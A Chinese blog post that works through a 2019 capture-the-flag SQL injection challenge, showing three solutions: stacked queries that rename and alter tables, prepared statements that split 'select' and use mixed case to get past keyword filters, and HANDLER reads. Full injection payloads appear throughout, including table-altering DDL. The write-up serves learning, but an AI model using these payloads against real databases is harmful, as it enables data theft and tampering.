# 梦开始的地方_第一次作业

距离上次写博客已经是一年之前，CSDN发的文章是2020-06-08，自己也已经没有学习网络安全一年多之久，现在虽仍然干不上自己喜欢的工作，但算是稳定下来，第一篇文章是Nepnep战队师傅BHU催我做的哈哈哈哈，感谢他，第一篇文章水一道题目，复习一下入门的sql注入吧。

##  第一种做法 堆叠注入

* * 题目:[强网杯 2019]随便注
* * 1.拿到题目 尝试一下1',发现是报错
* 2.尝试` 1' or 1=1# `可以把表中所有的数据都爆出来，但是看起来没有提示，没有我们想要的数据
* 3.接着使用联合查询` 1' union select 1--+ `发现提示过滤了常用的一些参数 
* 4.接着尝试一下花招发现可以堆叠注入，尝试  `0';show databases;#`发现可以爆出所有数据库，可以使用堆叠注入
* 5.开始查表 `0';show tables;# ` 发现 1919810931114514  和words  两个表
* 6.查看 两个表    ` 0';desc words;#`         `0';desc 1919810931114514;#`  发现1919810931114514具有flag列  把目标定在这里！这里注意一个问题就是由于字段的数据类型查询 1919810931114514  时使用的引号 要用 ` 这个也就是反单引号   和~一个格子的
* 7.查看words表中  发现 其实就是我们默认查询的数据也就是题目给的输入框的数据，即之前显示的`1' or 1=1#` 的数据
* 8.接下来的思路就是改名名字，这样就可以用`1' or 1=1#`直接查询到flag字段名字了
* 9.输入： 

* `0';rename table words to words1;rename table `1919810931114514` to words;alter table words change flag id varchar(100) CHARACTER SET utf8 COLLATE utf8_general_ci NOT NULL;desc  words;#`

* 将words改成words1      1919810931114514改成words     flag 改成id    查询一下words内容 

* 10.输入    1' or 1=1#  直接出flag结果。

`总结堆叠注入其实就是用；将sql语句结束，进而后面跟自己构造的语句`

## 第二种方法 预编译+堆叠注入

所谓预编译我的理解就是因为有些语句大同小异，只是变换一个字符，每次都写效率过低，而预编译就是提前定义好该内容  以便下次使用

而本道题是将select过滤掉了，那么我们可以利用concat函数拼接在一起

下面是用法

`SET;									# 用于设置变量名和值`
`PREPARE stmt_name FROM preparable_stmt;	# 用于预备一个语句，并赋予名称，以后可以引用该语句`
`EXECUTE stmt_name;			 			# 执行语句`
`{DEALLOCATE | DROP} PREPARE stmt_name;	# 用来释放掉预处理的语句`

`payload：`
`-1';`
`set @sql=CONCAT('se','lect * from `1919810931114514`;');`  #利用concat函数将select拼接`
`prepare stmt from @sql;`
`execute stmt;`

输入以上payload后提示：
strstr($inject, "set") && strstr($inject, "prepare")
本题利用strstr()过滤了set和preopare  ，但是strstr()对大小写敏感，故可以用 大小写进行绕过
最终payload：

`-1';Set @sql = CONCAT('se','lect * from `1919810931114514`;');Prepare stmt from @sql;EXECUTE stmt;#`

## 第三种做法:handler
mysql除可使用select查询表中的数据，也可使用handler语句，这条语句使我们能够一行一行的浏览一个表中的数据，不过handler语句并不具备select语句的所有功能。
payload:
``1';``
``handler `1919810931114514` open;``
``handler `1919810931114514` read first;-- +``

最后出现这个洞的原因是：multi_query()执行一条或多条sql语句，然后将结果全部输出
以后注意multi_query()这个函数！！

参考：
* https://www.cnblogs.com/wjw-zm/p/12359735.html
* https://www.cnblogs.com/wjw-zm/p/12359735.html
* https://www.manongdao.com/article-1852783.html
* https://blog.csdn.net/qq_44657899/article/details/103239145


